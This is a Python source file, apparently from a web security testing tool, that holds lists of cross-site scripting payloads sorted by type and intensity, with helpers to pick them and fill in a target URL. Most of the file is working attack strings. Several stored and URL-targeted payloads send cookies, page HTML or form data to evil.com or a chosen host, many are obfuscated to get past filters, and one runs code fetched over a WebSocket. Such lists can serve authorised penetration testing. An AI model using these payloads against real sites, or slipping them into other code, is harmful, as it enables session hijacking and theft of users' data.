"""
XSS (Cross-Site Scripting) Payload Templates

Contains template patterns for various XSS attack types across different intensity levels.
"""

from ..models import IntensityLevel


class XSSTemplates:
    """XSS payload templates organized by technique and intensity."""
    
    # Reflected XSS payloads
    REFLECTED_BASIC = [
        "<script>alert('XSS')</script>",
        "<script>alert(1)</script>",
        "<img src=x onerror=alert('XSS')>",
        "<svg onload=alert('XSS')>",
        "<body onload=alert('XSS')>",
        "<iframe src=javascript:alert('XSS')>",
        "<input onfocus=alert('XSS') autofocus>",
        "<select onfocus=alert('XSS') autofocus>",
        "<textarea onfocus=alert('XSS') autofocus>",
        "<keygen onfocus=alert('XSS') autofocus>"
    ]
    
    REFLECTED_MEDIUM = [
        "<script>alert(String.fromCharCode(88,83,83))</script>",
        "<img src=x onerror=alert(document.cookie)>",
        "<svg/onload=alert(document.domain)>",
        "<iframe src=javascript:alert(document.location)>",
        "<script>eval(String.fromCharCode(97,108,101,114,116,40,49,41))</script>",
        "<img src=x onerror=prompt('XSS')>",
        "<svg onload=confirm('XSS')>",
        "<script>setTimeout('alert(1)',1000)</script>",
        "<img src=x onerror=window.open('http://evil.com')>",
        "<script>document.write('<img src=x onerror=alert(1)>')</script>"
    ]
    
    REFLECTED_ADVANCED = [
        "<script>eval(atob('YWxlcnQoJ1hTUycp'))</script>",
        "<img src=x onerror=eval(String.fromCharCode(97,108,101,114,116,40,100,111,99,117,109,101,110,116,46,99,111,111,107,105,101,41))>",
        "<svg/onload=eval(unescape('%61%6c%65%72%74%28%31%29'))>",
        "<iframe src=javascript:eval(String.fromCharCode(97,108,101,114,116,40,49,41))>",
        "<script>Function('alert(1)')()</script>",
        "<img src=x onerror=Function('alert(document.cookie)')()>",
        "<svg onload=setTimeout(Function('alert(1)'),100)>",
        "<script>[].constructor.constructor('alert(1)')()</script>",
        "<img src=x onerror=[].constructor.constructor('alert(document.domain)')()>",
        "<svg/onload=top[String.fromCharCode(97,108,101,114,116)](1)>"
    ]
    
    # Stored XSS payloads
    STORED_BASIC = [
        "<script>alert('Stored XSS')</script>",
        "<img src=x onerror=alert('Stored')>",
        "<svg onload=alert('Stored')>",
        "<iframe src=javascript:alert('Stored')>",
        "<body onload=alert('Stored')>",
        "<input type=image src=x onerror=alert('Stored')>",
        "<video src=x onerror=alert('Stored')>",
        "<audio src=x onerror=alert('Stored')>",
        "<object data=javascript:alert('Stored')>",
        "<embed src=javascript:alert('Stored')>"
    ]
    
    STORED_MEDIUM = [
        "<script>alert('Stored: '+document.cookie)</script>",
        "<img src=x onerror=fetch('http://evil.com?cookie='+document.cookie)>",
        "<svg onload=new Image().src='http://evil.com?data='+btoa(document.cookie)>",
        "<iframe src=javascript:fetch('http://evil.com',{method:'POST',body:document.cookie})>",
        "<script>localStorage.setItem('xss','payload');alert(localStorage.getItem('xss'))</script>",
        "<img src=x onerror=sessionStorage.setItem('xss',document.cookie);alert('Stored')>",
        "<svg onload=document.location='http://evil.com?'+document.cookie>",
        "<script>setTimeout(function(){alert('Delayed Stored XSS')},5000)</script>",
        "<img src=x onerror=eval('alert(\"Stored via eval\")')>",
        "<svg/onload=Function('alert(\"Stored via Function\")')()>"
    ]
    
    STORED_ADVANCED = [
        "<script>eval(atob('ZmV0Y2goJ2h0dHA6Ly9ldmlsLmNvbT9jb29raWU9Jytkb2N1bWVudC5jb29raWUp'))</script>",
        "<img src=x onerror=eval(String.fromCharCode(102,101,116,99,104,40,39,104,116,116,112,58,47,47,101,118,105,108,46,99,111,109,63,99,111,111,107,105,101,61,39,43,100,111,99,117,109,101,110,116,46,99,111,111,107,105,101,41))>",
        "<svg/onload=top[String.fromCharCode(101,118,97,108)](atob('YWxlcnQoZG9jdW1lbnQuY29va2llKQ=='))>",
        "<iframe src=javascript:[].constructor.constructor(atob('YWxlcnQoZG9jdW1lbnQuY29va2llKQ=='))()>",
        "<script>Object.constructor.constructor('fetch(\"http://evil.com?data=\"+btoa(document.cookie))')();</script>",
        "<img src=x onerror=top['Function']('return fetch(\"http://evil.com?cookie=\"+document.cookie)')()>",
        "<svg onload=window['eval'](unescape('%66%65%74%63%68%28%22%68%74%74%70%3A%2F%2F%65%76%69%6C%2E%63%6F%6D%3F%63%6F%6F%6B%69%65%3D%22%2B%64%6F%63%75%6D%65%6E%74%2E%63%6F%6F%6B%69%65%29'))>",
        "<script>with(document)with(body)innerHTML=atob('PGltZyBzcmM9eCBvbmVycm9yPWFsZXJ0KGRvY3VtZW50LmNvb2tpZSk+')</script>",
        "<img src=x onerror=top[atob('ZXZhbA==')](atob('YWxlcnQoZG9jdW1lbnQuY29va2llKQ=='))>",
        "<svg/onload=setTimeout(Function(atob('YWxlcnQoZG9jdW1lbnQuY29va2llKQ==')),1000)>"
    ]
    
    # DOM-based XSS payloads
    DOM_BASIC = [
        "<script>alert(location.hash)</script>",
        "<img src=x onerror=alert(location.search)>",
        "<svg onload=alert(document.URL)>",
        "<iframe src=javascript:alert(document.referrer)>",
        "<script>document.write(location.hash)</script>",
        "<img src=x onerror=document.write(location.search)>",
        "<svg onload=document.body.innerHTML=location.hash>",
        "<script>eval(location.hash.substr(1))</script>",
        "<img src=x onerror=eval(location.search.substr(1))>",
        "<svg/onload=Function(location.hash.substr(1))()>"
    ]
    
    DOM_MEDIUM = [
        "<script>if(location.hash)eval(location.hash.substr(1))</script>",
        "<img src=x onerror=location.search&&eval(decodeURIComponent(location.search.substr(1)))>",
        "<svg onload=document.URL.indexOf('#')>-1&&eval(location.hash.substr(1))>",
        "<iframe src=javascript:document.referrer&&eval(atob(document.referrer.split('=')[1]))>",
        "<script>var payload=location.hash.substr(1);payload&&Function(payload)()</script>",
        "<img src=x onerror=location.search.match(/payload=([^&]+)/)&&eval(decodeURIComponent(RegExp.$1))>",
        "<svg/onload=document.cookie.match(/xss=([^;]+)/)&&eval(decodeURIComponent(RegExp.$1))>",
        "<script>sessionStorage.getItem('payload')&&eval(sessionStorage.getItem('payload'))</script>",
        "<img src=x onerror=localStorage.getItem('xss')&&Function(localStorage.getItem('xss'))()>",
        "<svg onload=window.name&&eval(window.name)>"
    ]
    
    DOM_ADVANCED = [
        "<script>try{eval(atob(location.hash.substr(1)))}catch(e){}</script>",
        "<img src=x onerror=try{Function(String.fromCharCode.apply(null,location.search.substr(1).split(',').map(Number)))()}catch(e){}>",
        "<svg/onload=location.hash.match(/#(.+)/)&&eval(unescape(RegExp.$1.replace(/\\+/g,'%20')))>",
        "<iframe src=javascript:document.referrer.match(/data=([^&]+)/)&&eval(decodeURIComponent(escape(atob(RegExp.$1))))>",
        "<script>Object.defineProperty(window,'payload',{get:function(){return eval(location.hash.substr(1))}});payload</script>",
        "<img src=x onerror=with(location)hash&&eval(unescape(hash.substr(1).replace(/\\./g,'%')))>",
        "<svg onload=top.postMessage&&addEventListener('message',function(e){eval(e.data)})>",
        "<script>history.pushState&&history.replaceState(null,null,location.hash)&&eval(location.pathname.substr(1))</script>",
        "<img src=x onerror=WebSocket&&new WebSocket('ws://evil.com').onmessage=function(e){eval(e.data)}>",
        "<svg/onload=Worker&&new Worker('data:text/javascript,'+encodeURIComponent('postMessage(\"alert(1)\")'))>"
    ]
    
    # URL-targeted XSS payloads
    URL_TARGETED_BASIC = [
        "<script>window.location='{url}/xss-test'</script>",
        "<img src=x onerror=window.open('{url}/malicious')>",
        "<svg onload=document.location='{url}/redirect'>",
        "<iframe src='{url}/frame-test'>",
        "<script>fetch('{url}/data-exfil?cookie='+document.cookie)</script>",
        "<img src=x onerror=new Image().src='{url}/log?data='+document.cookie>",
        "<svg/onload=navigator.sendBeacon('{url}/beacon',document.cookie)>",
        "<script>XMLHttpRequest&&new XMLHttpRequest().open('GET','{url}/xhr?data='+btoa(document.cookie))</script>",
        "<img src=x onerror=document.forms[0]&&(document.forms[0].action='{url}/form-hijack')>",
        "<svg onload=history.pushState(null,null,'{url}/history-manipulation')>"
    ]
    
    URL_TARGETED_MEDIUM = [
        "<script>if(confirm('Redirect to {url}?'))location='{url}'</script>",
        "<img src=x onerror=setTimeout(function(){{location='{url}/delayed'}},3000)>",
        "<svg/onload=setInterval(function(){{new Image().src='{url}/heartbeat?t='+Date.now()}},5000)>",
        "<iframe src=javascript:parent.postMessage('XSS from {url}','*')>",
        "<script>WebSocket&&new WebSocket('ws://{url}/ws').send(document.cookie)</script>",
        "<img src=x onerror=localStorage.setItem('target','{url}');alert('Target set to '+localStorage.getItem('target'))>",
        "<svg onload=sessionStorage.setItem('redirect','{url}');location=sessionStorage.getItem('redirect')>",
        "<script>document.cookie='target={url}; path=/';alert('Cookie set for '+document.cookie.match(/target=([^;]+)/)[1])</script>",
        "<img src=x onerror=document.domain.includes('{url}'.split('//')[1].split('/')[0])&&alert('Same domain as {url}')>",
        "<svg/onload='{url}'.match(/https?:\\/\\/([^/]+)/)&&(document.title='Redirecting to '+RegExp.$1)>"
    ]
    
    URL_TARGETED_ADVANCED = [
        "<script>eval('fetch(\\''+atob('{url_base64}')+'/advanced\\',{{method:\\'POST\\',body:btoa(document.documentElement.outerHTML)}})')</script>",
        "<img src=x onerror=Function('return fetch(\\''+'{url}'+'/exfil\\',{{method:\\'POST\\',body:JSON.stringify({{cookies:document.cookie,url:location.href,referrer:document.referrer}})}})')()",
        "<svg/onload=top[String.fromCharCode(101,118,97,108)]('new Image().src=\"{url}/advanced?data=\"+encodeURIComponent(btoa(document.cookie))')>",
        "<iframe src=javascript:[].constructor.constructor('location=\"{url}/constructor-redirect\"')()>",
        "<script>Object.defineProperty(window,'target',{{get:function(){{return '{url}'}}}});eval('location=target+\"/property-redirect\"')</script>",
        "<img src=x onerror=with({{target:'{url}'}})eval('new Image().src=target+\"/with-scope?data=\"+btoa(document.cookie)')>",
        "<svg onload=Promise.resolve('{url}').then(url=>fetch(url+'/promise?data='+btoa(document.cookie)))>",
        "<script>async function exfil(){{await fetch('{url}/async',{{method:'POST',body:new FormData(document.forms[0])}})}}exfil()</script>",
        "<img src=x onerror='{url}'.split('').reverse().join('')&&eval('location=\"{url}/reverse-check\"')>",
        "<svg/onload=btoa('{url}').split('').map((c,i)=>String.fromCharCode(c.charCodeAt(0)^i)).join('')&&location='{url}/obfuscated'>"
    ]
    
    # Filter bypass payloads
    BYPASS_BASIC = [
        "<ScRiPt>alert('XSS')</ScRiPt>",
        "<SCRIPT>alert('XSS')</SCRIPT>",
        "<img src=x onerror=alert('XSS') />",
        "<svg/onload=alert('XSS')/>",
        "<iframe src=\"javascript:alert('XSS')\">",
        "<body onload=\"alert('XSS')\">",
        "<input onfocus=\"alert('XSS')\" autofocus />",
        "<select onfocus=\"alert('XSS')\" autofocus>",
        "<textarea onfocus=\"alert('XSS')\" autofocus>",
        "<keygen onfocus=\"alert('XSS')\" autofocus />"
    ]
    
    BYPASS_MEDIUM = [
        "<script>al\\u0065rt('XSS')</script>",
        "<img src=x on\\u0065rror=alert('XSS')>",
        "<svg/on\\u006coad=alert('XSS')>",
        "<iframe src=java\\u0073cript:alert('XSS')>",
        "<script>\\u0061lert('XSS')</script>",
        "<img src=x onerror=\\u0061lert('XSS')>",
        "<svg onload=\\u0061lert('XSS')>",
        "<script>eval('\\u0061lert(1)')</script>",
        "<img src=x onerror=eval('\\u0061lert(1)')>",
        "<svg/onload=Function('\\u0061lert(1)')()>"
    ]
    
    BYPASS_ADVANCED = [
        "<script>window['al'+'ert']('XSS')</script>",
        "<img src=x onerror=window['al'+'ert']('XSS')>",
        "<svg/onload=top['al'+'ert']('XSS')>",
        "<iframe src=javascript:top['al'+'ert']('XSS')>",
        "<script>this['al'+'ert']('XSS')</script>",
        "<img src=x onerror=self['al'+'ert']('XSS')>",
        "<svg onload=parent['al'+'ert']('XSS')>",
        "<script>(alert)('XSS')</script>",
        "<img src=x onerror=(alert)('XSS')>",
        "<svg/onload=[alert][0]('XSS')>"
    ]
    
    @classmethod
    def get_templates_by_intensity(cls, intensity_level: IntensityLevel):
        """Get all XSS templates for a specific intensity level."""
        templates = {
            'reflected': [],
            'stored': [],
            'dom': [],
            'bypass': []
        }
        
        if intensity_level == IntensityLevel.BASIC:
            templates['reflected'] = cls.REFLECTED_BASIC
            templates['stored'] = cls.STORED_BASIC
            templates['dom'] = cls.DOM_BASIC
            templates['bypass'] = cls.BYPASS_BASIC
            templates['url_targeted'] = cls.URL_TARGETED_BASIC
        elif intensity_level == IntensityLevel.MEDIUM:
            templates['reflected'] = cls.REFLECTED_BASIC + cls.REFLECTED_MEDIUM
            templates['stored'] = cls.STORED_BASIC + cls.STORED_MEDIUM
            templates['dom'] = cls.DOM_BASIC + cls.DOM_MEDIUM
            templates['bypass'] = cls.BYPASS_BASIC + cls.BYPASS_MEDIUM
            templates['url_targeted'] = cls.URL_TARGETED_BASIC + cls.URL_TARGETED_MEDIUM
        elif intensity_level == IntensityLevel.ADVANCED:
            templates['reflected'] = cls.REFLECTED_BASIC + cls.REFLECTED_MEDIUM + cls.REFLECTED_ADVANCED
            templates['stored'] = cls.STORED_BASIC + cls.STORED_MEDIUM + cls.STORED_ADVANCED
            templates['dom'] = cls.DOM_BASIC + cls.DOM_MEDIUM + cls.DOM_ADVANCED
            templates['bypass'] = cls.BYPASS_BASIC + cls.BYPASS_MEDIUM + cls.BYPASS_ADVANCED
            templates['url_targeted'] = cls.URL_TARGETED_BASIC + cls.URL_TARGETED_MEDIUM + cls.URL_TARGETED_ADVANCED
        
        return templates
    
    @classmethod
    def get_all_templates(cls):
        """Get all XSS templates across all intensity levels."""
        return {
            'reflected': cls.REFLECTED_BASIC + cls.REFLECTED_MEDIUM + cls.REFLECTED_ADVANCED,
            'stored': cls.STORED_BASIC + cls.STORED_MEDIUM + cls.STORED_ADVANCED,
            'dom': cls.DOM_BASIC + cls.DOM_MEDIUM + cls.DOM_ADVANCED,
            'bypass': cls.BYPASS_BASIC + cls.BYPASS_MEDIUM + cls.BYPASS_ADVANCED,
            'url_targeted': cls.URL_TARGETED_BASIC + cls.URL_TARGETED_MEDIUM + cls.URL_TARGETED_ADVANCED
        }
    
    @classmethod
    def apply_custom_parameters(cls, template: str, substitutions: dict):
        """Apply custom parameter substitutions to a template."""
        result = template
        
        # Replace common placeholders
        for key, value in substitutions.items():
            placeholder = f"{{{key}}}"
            result = result.replace(placeholder, str(value))
        
        # Replace XSS-specific placeholders
        if '{param}' in result:
            param_name = substitutions.get('param', 'id')
            result = result.replace('{param}', param_name)
        
        if '{url}' in result:
            url = substitutions.get('url', 'http://evil.com')
            result = result.replace('{url}', url)
        
        return result